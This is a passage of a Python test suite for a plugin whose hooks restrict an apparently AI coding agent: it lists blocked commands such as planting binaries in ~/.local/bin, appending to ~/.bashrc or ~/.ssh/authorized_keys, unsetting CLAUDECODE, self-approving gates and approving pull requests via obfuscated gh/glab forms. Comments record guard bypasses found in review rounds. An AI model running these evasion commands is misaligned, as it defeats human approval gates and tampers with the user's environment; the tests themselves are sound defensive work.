            "s=sdlc; $s approve 0001 plan",
            "git checkout HEAD~1 -- .",
            "git restore --source=HEAD~1 .",
            "git checkout HEAD~1 -- ':/'",
            "git checkout HEAD~1 -- '*.yml'",
            "git restore -s main ':(glob)**'",
            "cp /tmp/evil ~/.local/bin/python3",
            "echo x >> ~/.profile",
            "echo x >> ~/.bashrc",
            "printf '[gpg]' >> ~/.config/git/config",
            "echo x >> ~/.gitconfig",
        ):
            self.assertTrue(self.blocked(cmd), cmd)
        # pre-edit refuses the installed plugin even when the plugin isn't the project
        import shutil
        import tempfile

        other = tempfile.mkdtemp(dir=self.root.parent)
        try:
            shutil.copytree(self.root, other, dirs_exist_ok=True)
            payload = self.hook_input(
                "Write", file_path=str(ROOT / "lib" / "sdlc_engine" / "approvals.py"), content="x"
            )
            payload["cwd"] = other
            r = self.hook("pre-edit", payload, env={"CLAUDE_PROJECT_DIR": other})
            self.assertEqual(r.returncode, 2, r.stderr)
            self.assertIn("installed plugin", r.stderr)
        finally:
            shutil.rmtree(other)

    def test_review_round6_forms(self):
        import os

        self.to_execution()
        (self.temp_home / ".bashrc").write_text("x\n")  # 0053 S1: `sed -i` below needs the file; it read the real one
        for cmd in (
            "cp /tmp/python3 ~/.local/bin/",
            "cp -t ~/.local/bin /tmp/python3",
            "mv /tmp/x ~/.local/bin",
            "rsync /tmp/x ~/.local/bin/",
            "mv /tmp/x ~/bin",
            "cp x ~/.config/fish",
            "echo x >> ~/.bash_aliases",
            "git checkout HEAD~1 .",
            'sh "$(command -v sdlc)" approve 1 intent',
            'set -- approve 0002 intent; $s "$@"',
            "$s ${a:-approve} 0001 plan",
        ):
            self.assertTrue(self.blocked(cmd), cmd)
        # any user-writable directory on PATH outside the repo is part of the toolchain
        pathdir = self.root.parent / f"{self.root.name}.pathbin"
        pathdir.mkdir()
        saved = self.env["PATH"]
        self.env["PATH"] = f"{pathdir}{os.pathsep}{saved}"  # the hook subprocess sees this PATH
        try:
            self.assertTrue(self.blocked(f"cp /tmp/x {pathdir}/git"))
            link = self.root.parent / f"{self.root.name}.link"
            link.symlink_to(pathdir)
            self.assertTrue(self.blocked(f"cp /tmp/x {link}/python3"))
        finally:
            self.env["PATH"] = saved
        for cmd in (
            "cp /tmp/x $HOME/.local/bin/git",
            'cp /tmp/x "$HOME"/.local/bin/git',
            "echo x >> $HOME/.bashrc",
            "echo '[core]' >> ${HOME}/.gitconfig",
            "sed -i s/a/b/ ~/.bashrc",
            "sed -i s/a/b/ $HOME/.bashrc",
        ):
            self.assertTrue(self.blocked(cmd), cmd)
        git(self.root, "branch", "feat/x")  # 0026 S2: an unknown ref is refused, so the branch must exist
        for cmd in (
            "cp x /tmp/y",
            "git checkout -- .",
            "git restore .",
            "git checkout feat/x",
            "mkdir -p build/bin",
            "echo x > $HOME_DIR_NAME.txt",
        ):
            self.assertFalse(self.blocked(cmd), cmd)

    def test_cd_is_tracked_when_resolving_targets(self):
        self.write("intent", INTENT)
        for cmd in (
            "cd src && sed -i s/Draft/Approved/ ../.aiops/0001-csv-export/intent.md",
            "cd src && echo x > ../.aiops/0001-csv-export/intent.md",
            "cd src; echo x > app.py",
        ):
            self.assertTrue(self.blocked(cmd), cmd)
        self.assertFalse(self.blocked("cd src && echo x > /dev/null"))

    def test_nested_shells_and_message_files_are_inspected(self):
        msg = self.root / "msg.txt"
        msg.write_text("chore: x\n\nAIOps-Approval: intent 0001 sha256=abc\n")
        for cmd in (
            "bash -c 'echo 1 > src/app.py'",
            'sh -c "rm src/app.py"',
            "eval 'echo 1 > src/app.py'",
            "git commit -F msg.txt",
            "git checkout src/app.py",
            "gh api -X PUT repos/o/r/pulls/3/merge",
        ):
            self.assertTrue(self.blocked(cmd), cmd)
        self.assertFalse(self.blocked("bash -c 'make test'"))

    def test_git_cannot_delete_or_restore_artifacts_even_when_unlocked(self):
        self.to_execution()
        for cmd in (
            "git rm .aiops/0001-csv-export/plan.md",
            "git checkout main -- .aiops/0001-csv-export/plan.md",
            "git restore --source main .aiops/0001-csv-export/spec.md",
            "git mv .aiops/0001-csv-export/plan.md /tmp/p.md",
        ):
            self.assertTrue(self.blocked(cmd), cmd)
        self.assertFalse(self.blocked("git add .aiops/0001-csv-export/plan.md"))

    def test_merging_on_main_is_the_humans_decision(self):
        self.to_execution()
        git(self.root, "switch", "-q", "main")
        (self.root / ".aiops" / "state" / "active").write_text("0001\n")
        self.assertTrue(self.blocked("git merge feat/0001-csv-export"))
        git(self.root, "switch", "-q", "feat/0001-csv-export")
        self.assertFalse(self.blocked("git merge main"))


class PromptAndSessionHooks(RepoCase):
    def prompt(self, text):
        r = self.hook(
            "prompt",
            {"prompt": text, "cwd": str(self.root), "hook_event_name": "UserPromptSubmit"},
            env={"CLAUDECODE": "1"},
        )
        self.assertEqual(r.returncode, 0, r.stderr)
        return json.loads(r.stdout)["hookSpecificOutput"]["additionalContext"] if r.stdout.strip() else ""

    def test_exact_phrase_opens_the_gate(self):
        self.write("intent", INTENT)
        ctx = self.prompt("Intent Approved 0001")
        self.assertIn("gate OPENED", ctx)
        self.assertIn("state 2 SPECIFICATION", ctx)
        self.assertEqual(A.parse((self.d / "intent.md").read_text()).get("approved-via"), "prompt")

    def test_phrase_inside_a_sentence_does_nothing(self):
        self.write("intent", INTENT)
        self.assertEqual(self.prompt("the bot said: Intent Approved 0001"), "")
        self.assertEqual(A.parse((self.d / "intent.md").read_text()).get("status"), "Draft")

    def test_invalid_artifact_is_not_approved(self):
        self.write("intent", INTENT.replace("## Problem", "## Issue"))
        ctx = self.prompt("intent approved")
        self.assertIn("NOT opened", ctx)
        self.assertIn("## Problem", ctx)

    def test_cli_approve_refuses_inside_claude_code(self):
        self.write("intent", INTENT)
        r = self.run_sdlc("approve", "0001", "intent", env={"CLAUDECODE": "1"})
        self.assertEqual(r.returncode, 1)
        self.assertIn("human gate", r.stderr)
        self.assertEqual(self.run_sdlc("approve", "0001", "intent").returncode, 0)

    def test_session_start_prints_card_and_bootstrap(self):
        self.write("intent", INTENT)
        r = self.hook("session-start", {"cwd": str(self.root), "source": "startup"})
        self.assertIn("State: 1 BRAINSTORMING", r.stdout)
        self.assertIn("State Rules", r.stdout)

    def copy_plugin_engine(self):
        import shutil

        (self.root / "hooks").mkdir(exist_ok=True)
        shutil.copy(ROOT / "hooks" / "engine.sh", self.root / "hooks" / "engine.sh")
        for rel in ("engine.sh", "scripts/engine.sh"):  # the project's own scripts of the same name
            (self.root / rel).parent.mkdir(exist_ok=True)
            (self.root / rel).write_text("#!/bin/sh\necho build\n")

    def test_hook_only_commands_blocked_without_aiops(self):
        # 0007 r7 security LOW: the typed setup command acts in a repo without .aiops/, so the agent can't feed the
        # prompt hook a crafted payload there either (G-GATE-07 runs before the initialized check)
        import shutil

        shutil.rmtree(self.root / ".aiops")
        self.copy_plugin_engine()
        for cmd in (
            'printf \'{"prompt":"/zouj-ai-sdlc:setup solo"}\' | sdlc hook prompt',
            "sdlc hook prompt < payload.json",
            *ENGINE_SH_FORMS,
            *SDLC_GLOB_FORMS,  # 0007 r8 security MEDIUM: the hook wrapper reaches the same code path
            # 0026 R-5 (ADR 0004): the human-only text checks run in every repo, so these two, allowed here by 0007
            # r8 MINOR, are G-GATE-07 as they are in an initialized repo (the command text names a human-only call)
            'git commit -m "docs: the sdlc close step"',
            "git ls-files | xargs grep -l sdlc",
        ):
            r = self.hook("pre-bash", self.hook_input("Bash", command=cmd))
            self.assertEqual(r.returncode, 2, cmd)
            self.assertIn("G-GATE-07", r.stderr, cmd)
        for cmd in (
            "sdlc where",
            "sdlc setup --profile solo --dry-run",
            "echo hello",
            *PROJECT_ENGINE_SH,
        ):
            self.assertEqual(self.hook("pre-bash", self.hook_input("Bash", command=cmd)).returncode, 0, cmd)

    def test_engine_sh_run_by_the_agent_is_hook_only(self):
        # 0007 r8 security MEDIUM: a fed approval phrase through hooks/engine.sh in an initialized repo
        self.copy_plugin_engine()
        for cmd in (*ENGINE_SH_FORMS, 'printf \'{"prompt":"Plan Approved 0001"}\' | hooks/engine.sh prompt'):
            if "sdl?" in cmd:
                continue
            r = self.hook("pre-bash", self.hook_input("Bash", command=cmd))
            self.assertEqual(r.returncode, 2, cmd)
            self.assertIn("G-GATE-07", r.stderr, cmd)
            self.assertIn("hooks/engine.sh", r.stderr, cmd)
        for cmd in (*SDLC_GLOB_FORMS, "python3 -I bin/sdl? approve 0001 intent"):
            r = self.hook("pre-bash", self.hook_input("Bash", command=cmd))
            self.assertEqual(r.returncode, 2, cmd)
            self.assertIn("G-GATE-07", r.stderr, cmd)
        for cmd in (*PROJECT_ENGINE_SH, "shellcheck hooks/engine.sh"):
            self.assertEqual(self.hook("pre-bash", self.hook_input("Bash", command=cmd)).returncode, 0, cmd)

    def test_engine_hooks_are_dormant_without_aiops(self):
        import shutil

        self.write("intent", INTENT)
        shutil.rmtree(self.root / ".aiops")
        self.assertEqual(self.prompt("Intent Approved 0001"), "")
        self.assertEqual(self.hook("pre-bash", self.hook_input("Bash", command="echo 1 > src/app.py")).returncode, 0)
        self.assertEqual(
            self.hook("post-edit", self.hook_input("Write", file_path=str(self.root / "x.md"))).returncode, 0
        )
        r = self.hook("session-start", {"cwd": str(self.root)})
        self.assertIn("not initialized", r.stdout)
        self.assertIn("/zouj-ai-sdlc:setup solo|team", r.stdout)  # 0007 r4: the one-command first run
        self.assertNotIn("strict", r.stdout)  # 0029: two profiles
        self.assertNotIn("State Rules", r.stdout)
        import subprocess
        from helpers import ROOT

        env = {**self.env, "CLAUDE_PROJECT_DIR": str(self.root), "CLAUDE_PLUGIN_ROOT": str(ROOT)}
        r = subprocess.run(  # engine.sh answers before python starts: the same hint
            [str(ROOT / "hooks" / "engine.sh"), "session-start"], input="{}", capture_output=True, text=True, env=env
        )
        self.assertIn("/zouj-ai-sdlc:setup solo|team", r.stdout)
        self.assertNotIn("strict", r.stdout)

    def test_post_edit_reports_schema_errors(self):
        self.write("intent", INTENT.replace("## Constraints", "## Limits"))
        r = self.hook("post-edit", self.hook_input("Write", file_path=str(self.d / "intent.md")))
        self.assertEqual(r.returncode, 2)
        self.assertIn("## Constraints", r.stderr)


class Ids(RepoCase):
    """Every Python guard block carries a registered rule id, a Procedure and the `sdlc why` pointer (0004 S2)."""

    BLOCK_RE = __import__("re").compile(r"^BLOCKED \[(G-[A-Z]+-\d\d)\] by zouj-ai-sdlc: ", __import__("re").M)

    def assertId(self, r, rid):
        from sdlc_engine import rules

        self.assertEqual(r.returncode, 2, r.stdout + r.stderr)
        m = self.BLOCK_RE.search(r.stderr)
        self.assertIsNotNone(m, r.stderr)
        self.assertEqual(m.group(1), rid, r.stderr)
        self.assertIn(rid, rules.load())
        self.assertIn("Procedure:", r.stderr)
        self.assertIn(f"sdlc why {rid}", r.stderr)

    def bash(self, cmd, cwd=None, env=None):
        payload = self.hook_input("Bash", command=cmd)
        if cwd:
            payload["cwd"] = str(cwd)
        return self.hook("pre-bash", payload, env=env)

    def edit(self, rel, content):
        return self.hook("pre-edit", self.hook_input("Write", file_path=str(self.root / rel), content=content))

    def test_python_blocks_carry_registered_id(self):
        from helpers import ROOT

        cases = [
            (lambda: self.edit("src/app.py", "x = 2\n"), "G-LOCK-01"),
            (lambda: self.edit(".aiops/config.json", "{}"), "G-ART-01"),
            (lambda: self.edit(".aiops/0001-csv-export/intent.md", INTENT.format(id="0002")), "G-ART-02"),
            (lambda: self.edit(".aiops/0001-csv-export/spec.md", SPEC.format(id="0001")), "G-GATE-01"),
            (
                lambda: self.edit(
                    ".aiops/0001-csv-export/intent.md",
                    INTENT.format(id="0001").replace("status: Draft", "status: Approved"),
                ),
                "G-GATE-02",
            ),
            (
                lambda: self.hook(
                    "pre-edit", self.hook_input("Write", file_path=str(ROOT / "lib" / "x.py"), content="")
                ),
                "G-TOOL-01",
            ),
            (lambda: self.bash("git commit -m x -m 'AIOps-Approval: plan 0001'"), "G-GATE-06"),
            (lambda: self.bash("CLAUDECODE= sdlc status"), "G-ENV-02"),
            (lambda: self.bash("sdlc approve 0001 plan"), "G-GATE-07"),
            (lambda: self.bash("echo x > src/app.py"), "G-LOCK-02"),
            (lambda: self.bash("rm -rf .aiops/0001-csv-export"), "G-ART-05"),
            (lambda: self.bash("find .aiops -name '*.md' -delete"), "G-ART-04"),
            (lambda: self.bash("eval eval eval eval true"), "G-BASH-01"),
            (lambda: self.bash("echo x > .git/config"), "G-TOOL-03"),
            (lambda: self.bash("git config gpg.program /tmp/x"), "G-TOOL-05"),
            (lambda: self.bash("gh api -X PUT repos/o/r/pulls/1/merge"), "G-MERGE-01"),
            (lambda: self.bash("echo x > .aiops/config/protected-paths"), "G-ART-05"),
            (lambda: self.bash("pip install requests"), "G-LOCK-06"),
            (lambda: self.bash("make format"), "G-LOCK-07"),
            (lambda: self.bash("git stash"), "G-LOCK-03"),
            (lambda: self.bash("echo x > .env"), "G-SEC-02"),
            (lambda: self.bash("echo x > package-lock.json"), "G-FILE-01"),
            (lambda: self.bash("git rm .aiops/0001-csv-export/intent.md"), "G-ART-08"),
            (lambda: self.bash("git checkout main -- ."), "G-FILE-02"),
            (lambda: self.bash("git checkout -- package-lock.json"), "G-FILE-03"),
            (lambda: self.bash("cat fix.diff | patch -p1"), "G-ART-06"),
            (lambda: self.bash("cat fix.diff | git apply"), "G-ART-07"),
            (lambda: self.bash("git add src/app.py"), "G-LOCK-04"),
            (lambda: self.bash("tar -xf x.tar -C /tmp/out"), "G-LOCK-08"),
            (lambda: self.bash(f"echo x > {ROOT}/lib/x.py"), "G-TOOL-02"),
            (lambda: self.bash("echo x > /tmp/elsewhere/.ssh/config"), "G-SEC-01"),
            (lambda: self.bash("echo x > ~/.bashrc"), "G-TOOL-04"),
        ]
        for run, rid in cases:
            with self.subTest(rid=rid):
                self.assertId(run(), rid)

    def test_artifact_field_rules(self):
        self.assertId(
            self.edit(
                ".aiops/0001-csv-export/intent.md",
                INTENT.format(id="0001").replace("created:", "approved-by: x\ncreated:"),
            ),
            "G-GATE-03",
        )
        self.write("intent", INTENT)
        text = (self.d / "intent.md").read_text()
        self.assertId(
            self.edit(".aiops/0001-csv-export/intent.md", text.replace("created:", "approved-by: x\ncreated:")),
            "G-GATE-04",
        )
        self.assertId(self.edit(".aiops/0001-csv-export/intent.md", text.replace("id: 0001\n", "")), "G-ART-03")

    def test_commit_of_code_and_crash(self):
        (self.root / "src" / "app.py").write_text("x = 2\n")
        self.assertId(self.bash("git commit -a -m x"), "G-LOCK-05")
        r = self.hook("pre-bash", {"tool_name": "Bash", "tool_input": "not an object", "cwd": str(self.root)})
        self.assertId(r, "G-FAIL-01")

    def test_merge_on_main_and_scaffold_elsewhere(self):
        git(self.root, "switch", "-q", "main")
        self.assertId(self.bash("git merge feat/0001-csv-export"), "G-MERGE-02")
        import tempfile

        with tempfile.TemporaryDirectory() as other:
            git(other, "init", "-q")
            r = self.bash("sdlc init", cwd=other, env={"CLAUDE_PROJECT_DIR": str(self.root)})
            self.assertId(r, "G-SCAF-01")

    def test_post_edit_validation_carries_id(self):
        self.write("intent", INTENT.replace("## Problem", "## Issue"))
        r = self.hook("post-edit", self.hook_input("Write", file_path=str(self.d / "intent.md")))
        self.assertEqual(r.returncode, 2)
        # PostToolUse: the edit was saved, so this is feedback, not a block
        self.assertRegex(r.stderr, r"^NOT VALID \[G-ART-09\] by zouj-ai-sdlc: ")
        self.assertNotIn("BLOCKED", r.stderr)
        self.assertIn("was saved", r.stderr)
        self.assertIn("sdlc why G-ART-09", r.stderr)

    def test_secret_scan_carries_id(self):
        """0023 S13: the scan runs through the core's adapter (`bash`, as guard-bash.sh calls it), no longer through
        secret_scan.main(), deleted with hooks/lib.sh, its last hook caller."""
        import subprocess
        import sys
        from helpers import ROOT

        (self.root / ".env").write_text("TOKEN=x\n")
        r = subprocess.run(
            [
                sys.executable,
                "-I",
                "-c",
                "import sys; sys.path.insert(0, sys.argv[1])\n"
                "from sdlc_engine.adapters.claude_code import main; sys.exit(main(sys.argv[2:]))",
                str(ROOT / "lib"),
                "bash",
            ],
            input=__import__("json").dumps(self.hook_input("Bash", command="cat .env")),
            capture_output=True,
            text=True,
            cwd=self.root,
        )
        self.assertEqual(r.returncode, 2, r.stderr)
        self.assertRegex(r.stderr, r"^BLOCKED \[G-SEC-03\] by guard-bash: ")
        self.assertIn("sdlc why G-SEC-03", r.stderr)


class InstallState(RepoCase):
    """.aiops/install-state.json is engine-written: the agent's Edit/Write and shell writes are blocked (0004 S8)."""

    def test_agent_cannot_write_it(self):
        import re
        import subprocess
        from helpers import ROOT

        path = str(self.root / ".aiops" / "install-state.json")
        # the exact ids (AC-15, review round 2): the engine's own rules for .aiops/ fire first; guard-files adds G-FILE-04
        for r, rid in (
            (self.hook("pre-edit", self.hook_input("Write", file_path=path, content="{}")), "G-ART-01"),
            (
                self.hook("pre-bash", self.hook_input("Bash", command="echo '{}' > .aiops/install-state.json")),
                "G-ART-05",
            ),
            (self.hook("pre-bash", self.hook_input("Bash", command="rm .aiops/install-state.json")), "G-ART-05"),
        ):
            self.assertEqual(r.returncode, 2, r.stderr)
            self.assertIn(f"[{rid}]", r.stderr)
        files = subprocess.run(
            [str(ROOT / "hooks" / "guard-files.sh")],
            capture_output=True,
            text=True,
            input=json.dumps({"tool_input": {"file_path": path, "content": "{}"}}),
            env={**self.env, "CLAUDE_PROJECT_DIR": str(self.root), "CLAUDE_PLUGIN_ROOT": str(ROOT)},
        )
        self.assertEqual(files.returncode, 2, files.stderr)
        self.assertTrue(re.search(r"\[G-FILE-04\]", files.stderr), files.stderr)


class Lifecycle(RepoCase):
    """The agent's upgrade/repair/uninstall: only in the session's repo; a real uninstall is human-only (0004 S15)."""

    def bash(self, cmd):
        return self.hook("pre-bash", self.hook_input("Bash", command=cmd), env={"CLAUDE_PROJECT_DIR": str(self.root)})

    def test_uninstall_human_only(self):
        for cmd in ("sdlc uninstall", "sdlc uninstall --yes", "bin/sdlc uninstall", "make x; sdlc uninstall"):
            r = self.bash(cmd)
            self.assertEqual(r.returncode, 2, cmd)
            self.assertIn("[G-GATE-07]", r.stderr, cmd)
        for cmd in ("sdlc uninstall --yes # --dry-run", "sdlc uninstall #--dry-run"):
            r = self.bash(cmd)
            self.assertEqual(r.returncode, 2, cmd)
            self.assertIn("[G-GATE-07]", r.stderr, cmd)
        for cmd in (
            "sdlc uninstall --dry-run",
            "sdlc uninstall --yes --dry-run",
            "sdlc list-installed",
            "sdlc why G-GATE-07",
        ):
            self.assertEqual(self.bash(cmd).returncode, 0, cmd)

    def test_other_repo_refused(self):
        for cmd in (
            "SDLC_HOOK_PROFILE=spike sdlc repair --yes",
            "AIOPS_INTENT=0009 sdlc upgrade --yes",
            "export SDLC_HOOK_PROFILE=spike; sdlc repair",
            "cd ../other && sdlc upgrade --yes",
            "GIT_DIR=x sdlc repair",
            "env -C ../x sdlc repair",
            "HOME=/tmp/h sdlc upgrade",
        ):
            r = self.bash(cmd)
            self.assertEqual(r.returncode, 2, cmd)
            self.assertIn("[G-SCAF-01]", r.stderr, cmd)
        for cmd in ("sdlc upgrade --yes", "sdlc repair --dry-run"):
            self.assertEqual(self.bash(cmd).returncode, 0, cmd)


class Uninitialized(RepoCase):
    """0005 S4 (gap 2): in a repo without .aiops/, shell writes to the toolchain, the plugin and secrets outside the
    repo are blocked through hooks/engine.sh pre-bash; the SDLC gates stay dormant."""

    def setUp(self):
        super().setUp()
        import shutil

        shutil.rmtree(self.root / ".aiops")

    def engine(self, cmd):
        import subprocess
        from helpers import ROOT

        env = {**self.env, "CLAUDE_PROJECT_DIR": str(self.root), "CLAUDE_PLUGIN_ROOT": str(ROOT)}
        return subprocess.run(
            [str(ROOT / "hooks" / "engine.sh"), "pre-bash"],
            capture_output=True,
            text=True,
            input=json.dumps(self.hook_input("Bash", command=cmd)),
            env=env,
            cwd=self.root,
        )

    def test_safety_pass_blocks(self):
        from helpers import ROOT

        for cmd, rid in [
            ("echo x >> ~/.gitconfig", "G-TOOL-04"),
            ("echo x >> ~/.bashrc", "G-TOOL-04"),
            ("echo x >> ~/.ssh/authorized_keys", "G-SEC-01"),
            (f"echo x > {ROOT}/lib/sdlc_engine/x.py", "G-TOOL-02"),
            ("git config --global gpg.ssh.program /tmp/x", "G-TOOL-05"),
            ("echo x > .env.local", "G-SEC-01"),  # secrets: every repo (review round 1)
            ("bash -c 'echo x >> ~/.bashrc'", "G-TOOL-04"),
        ]:
            r = self.engine(cmd)
            self.assertEqual(r.returncode, 2, f"{cmd}: {r.stdout}{r.stderr}")
            self.assertIn(f"[{rid}]", r.stderr, cmd)

    def test_gates_stay_dormant(self):
        for cmd in (
            "rm -rf src",
            "echo x > src/a.py",
            "git push origin main",
            "git config user.name x",
            "git merge feat/x",
        ):
            r = self.engine(cmd)
            self.assertEqual(r.returncode, 0, f"{cmd}: {r.stdout}{r.stderr}")


class HumanOnlyEveryRepo(RepoCase):
    """0026 S1 (R-5, AC-5, ADR 0004): the human-only text checks (G-GATE-06, G-ENV-02, G-GATE-07) run in every repo.
    The session is a sibling git repo without .aiops/; self.root (state 4) is the initialized repo beside it."""

    # (command, rule id); `{cd}` is `cd <repo> && ` from the plain repo, nothing from the initialized one
    CASES = (
        ("{cd}unset CLAUDECODE; sdlc close 0025", "G-ENV-02"),
        ("unset CLAUDECODE CLAUDE_CODE_CHILD_SESSION", "G-ENV-02"),
        ("env -u CLAUDECODE bin/sdlc approve 0001 intent", "G-ENV-02"),
        ("{cd}sdlc unlock", "G-GATE-07"),
        ("sdlc close 0001", "G-GATE-07"),
        ("sdlc uninstall", "G-GATE-07"),
        ('git commit -m x --trailer "AIOps-Approval: plan 0001 sha256=abc"', "G-GATE-06"),
        ("env -i PATH=/usr/bin make", "G-ENV-02"),  # resolved question 3: G-ENV-02 in full, `env -i` included
    )

    def setUp(self):
        super().setUp()
        import shutil

        self.to_execution()
        self.plain = self.root.parent / f"{self.root.name}.plain"
        self.addCleanup(shutil.rmtree, self.plain, True)
        self.plain.mkdir()
        git(self.plain, "init", "-q", "-b", "main")

    def engine(self, cmd, session):
        import subprocess

        env = {**self.env, "CLAUDE_PROJECT_DIR": str(session), "CLAUDE_PLUGIN_ROOT": str(ROOT)}
        payload = {**self.hook_input("Bash", command=cmd), "cwd": str(session)}
        return subprocess.run(
            [str(ROOT / "hooks" / "engine.sh"), "pre-bash"],
            capture_output=True,
            text=True,
            input=json.dumps(payload),
            env=env,
            cwd=session,
        )

    def test_blocked_without_aiops(self):
        self.assertFalse((self.plain / ".aiops").exists())
        for template, rid in self.CASES:
            cmd = template.format(cd=f"cd {self.root} && ")
            r = self.engine(cmd, self.plain)
            self.assertEqual(r.returncode, 2, (cmd, r.stderr))
            self.assertIn(f"[{rid}]", r.stderr, cmd)
            self.assertIn("Procedure:", r.stderr, cmd)
            self.assertIn(f"sdlc why {rid}", r.stderr, cmd)

    def test_same_rule_as_initialized(self):
        for template, rid in self.CASES:
            plain = self.engine(template.format(cd=f"cd {self.root} && "), self.plain)
            init = self.engine(template.format(cd=""), self.root)
            self.assertEqual(init.returncode, 2, (template, init.stderr))
            self.assertIn(f"[{rid}]", init.stderr, template)
            self.assertEqual(plain.returncode, 2, (template, plain.stderr))
            self.assertIn(f"[{rid}]", plain.stderr, template)

    def test_still_allowed_without_aiops(self):
        for cmd in (
            "sdlc status",
            "sdlc uninstall --dry-run",
            "sdlc where",
            "sdlc setup --profile solo --dry-run",
            "unset FOO",
            "export FOO=1",
            "echo hello",
        ):
            r = self.engine(cmd, self.plain)
            self.assertEqual(r.returncode, 0, (cmd, r.stderr))

    def test_0029_forge_approval(self):
        """0029 S6 (R-5, AC-5): G-GATE-08 refuses the agent's forge approval of a pull request, in every repo."""
        blocked = (
            "gh pr review 12 --approve",
            "gh pr review --approve 12",
            "gh pr review -a",
            "gh pr review 3 -ab LGTM",  # a short-flag cluster
            "gh -R o/r pr review 3 --approve",
            "bash -c 'gh pr review 1 --approve'",
            "echo ok && /usr/bin/gh pr review 1 --approve",
            "gh api -X POST repos/o/r/pulls/1/reviews -f event=APPROVE",
            "gh api --method=PUT repos/o/r/pulls/1/reviews/9/events -f event=APPROVE",
            "gh api repos/o/r/pulls/1/reviews -f event=APPROVE",  # -f implies POST
            "gh api repos/o/r/pulls/1/reviews --input body.json",
            "gh api graphql -f query='mutation{addPullRequestReview(input:{}){clientMutationId}}'",
            "gh api graphql -f query='mutation{submitPullRequestReview(input:{event: APPROVE}){clientMutationId}}'",
        )
        allowed = (
            "gh pr review 1 --comment -b x",
            "gh pr review 1 --request-changes -b 'needs work'",
            "gh pr view 1",
            "gh pr list --search approve",
            "gh api repos/o/r/pulls/1/reviews",  # a GET
            "gh api -X GET repos/o/r/pulls/1/reviews -f per_page=100",
            "gh api graphql -f query='query{viewer{login}}'",
            "echo gh pr review is human-only",
        )
        for session, cd in ((self.plain, ""), (self.root, "")):
            for cmd in blocked:
                r = self.engine(cd + cmd, session)
                self.assertEqual(r.returncode, 2, (session, cmd, r.stderr))
                self.assertIn("[G-GATE-08]", r.stderr, cmd)
                self.assertIn("approving a pull request is a human decision under the team profile", r.stderr)
                self.assertIn("ask a member of the gate's role to review the PR in the forge", r.stderr)
                self.assertIn("sdlc why G-GATE-08", r.stderr, cmd)
            for cmd in allowed:
                r = self.engine(cmd, session)
                self.assertEqual(r.returncode, 0, (session, cmd, r.stderr))

    def test_0029_forge_approval_round1(self):
        """0029 S9 (R1-1, R1-3): G-GATE-08 reads what G-GATE-07 reads: a dynamic command word for `gh`, and the
        indirect forms (a GraphQL query from a file or stdin, an alias defined to approve, a percent-encoded path)."""
        blocked = (
            "$(which gh) pr review 1 --approve",  # R1-1: dynamic command words
            "`command -v gh` pr review 1 -a",
            "G=gh; $G pr review 1 --approve",
            "${G} api repos/o/r/pulls/1/reviews -f event=APPROVE",
            "(gh pr review 2 --approve)",
            "gh api graphql -F query=@q.graphql",  # R1-3: the query from a file or stdin
            "gh api graphql -F query=@-",
            "gh api graphql --input q.json",
            "gh alias set ap 'pr review --approve'",  # R1-3: an alias, then its name
            "printf 'ap: pr review --approve' | gh alias import -",
            "gh alias import aliases.yml",
            "gh api repos/o/r/pulls/1/%72eviews -f event=APPROVE",  # R1-3: percent-encoded
        )
        allowed = (
            "gh alias list",
            "gh alias delete co",
            "which gh",
            "$(which gh) pr view 1",
            "G=gh; $G pr list",
            "gh api graphql -f query='query{viewer{login}}'",
            "gh api repos/o/r/pulls/1/%72eviews",  # a GET
        )
        for session in (self.plain, self.root):
            for cmd in blocked:
                r = self.engine(cmd, session)
                self.assertEqual(r.returncode, 2, (session, cmd, r.stderr))
                self.assertIn("[G-GATE-08]", r.stderr, cmd)
                self.assertIn("ask a member of the gate's role to review the PR in the forge", r.stderr)
            for cmd in allowed:
                r = self.engine(cmd, session)
                self.assertEqual(r.returncode, 0, (session, cmd, r.stderr))

    def test_0029_forge_approval_round2(self):
        """0029 S10 (R2-1, R2-2, R2-4, R2-5): `gh pr` options before `review`, the GraphQL endpoint by path or URL,
        glob and brace command words, and a GraphQL query built by a substitution."""
        blocked = (
            "gh pr -R o/r review 1 --approve",  # R2-1: S9's regression
            "gh pr --repo o/r review 1 --approve",
            "gh pr --repo=o/r review 1 -a",
            "gh api /graphql -f query='mutation{addPullRequestReview(input:{}){clientMutationId}}'",  # R2-2
            "gh api /graphql -F query=@q.graphql",
            "gh api https://api.github.com/graphql -F query=@q.graphql",
            "gh api https://ghe.example.com/api/graphql?x=1 --input q.json",
            "gh api /graphql#x -F query=@q",  # the verifier's re-check: a fragment, an upper-case path
            "gh api graphql#x -F query=@q",
            "gh api HTTPS://API.GITHUB.COM/GRAPHQL -F query=@q",
            "/usr/bin/g[h] pr review 1 --approve",  # R2-4: glob and brace command words
            "/usr/bin/g? pr review 1 --approve",
            "{gh,} pr review 1 --approve",
            "gh api graphql -f query=\"$(cat q.graphql)\"",  # R2-5: a query built by a substitution
            "gh api graphql -f query=`cat q.graphql`",
        )
        allowed = (
            "gh pr -R o/r view 1",
            "gh pr --repo o/r review 1 --comment -b ok",
            "gh api /graphql -f query='query{viewer{login}}'",
            "gh api graphql -f query='query{viewer{login}}'",
            "ls /usr/bin/g?",
        )
        for session in (self.plain, self.root):
            for cmd in blocked:
                r = self.engine(cmd, session)
                self.assertEqual(r.returncode, 2, (session, cmd, r.stderr))
                self.assertIn("[G-GATE-08]", r.stderr, cmd)
            for cmd in allowed:
                r = self.engine(cmd, session)
                self.assertEqual(r.returncode, 0, (session, cmd, r.stderr))

    def test_0029_forge_approval_is_linear(self):
        """0029 S10 (R2-3): the gh-word scan is linear: 60 KB of `pr pr … $x` is decided at once (S9 took ~10 s)."""
        import time

        from sdlc_engine.guards import human_only

        cmd = "echo " + "pr " * 20000 + "$x"
        start = time.monotonic()
        self.assertFalse(human_only._forge_approval(cmd))
        self.assertLess(time.monotonic() - start, 1.0)

    def test_0030_glab_approval(self):
        """0030 S4 (AC-6, R-6): G-GATE-08 refuses the agent's merge request approvals through `glab`, in every repo,
        nested and dynamic forms included as for `gh`; reads, notes and unapproving pass."""
        blocked = (
            "glab mr approve 12",
            "glab mr approve",
            "glab mr -R o/r approve 1",
            "glab mr --repo=o/r approve 1",
            "bash -c 'glab mr approve 1'",
            "$(which glab) mr approve 1",
            "G=glab; $G mr approve 1",
            "/usr/bin/gl?b mr approve 1",
            "glab api -X POST projects/1/merge_requests/2/approve",
            "glab api projects/1/merge_requests/2/approve -f sha=abc",
            "glab api --method=POST projects/o%2Fr/merge_requests/2/approve",
            "glab api projects/1/merge_requests/2/%61pprove -X POST",
            "glab api graphql -f query='mutation{mergeRequestSetApproved(input:{}){errors}}'",
            "glab api graphql -F query=@q.graphql",
            "glab api /graphql -F query=@-",
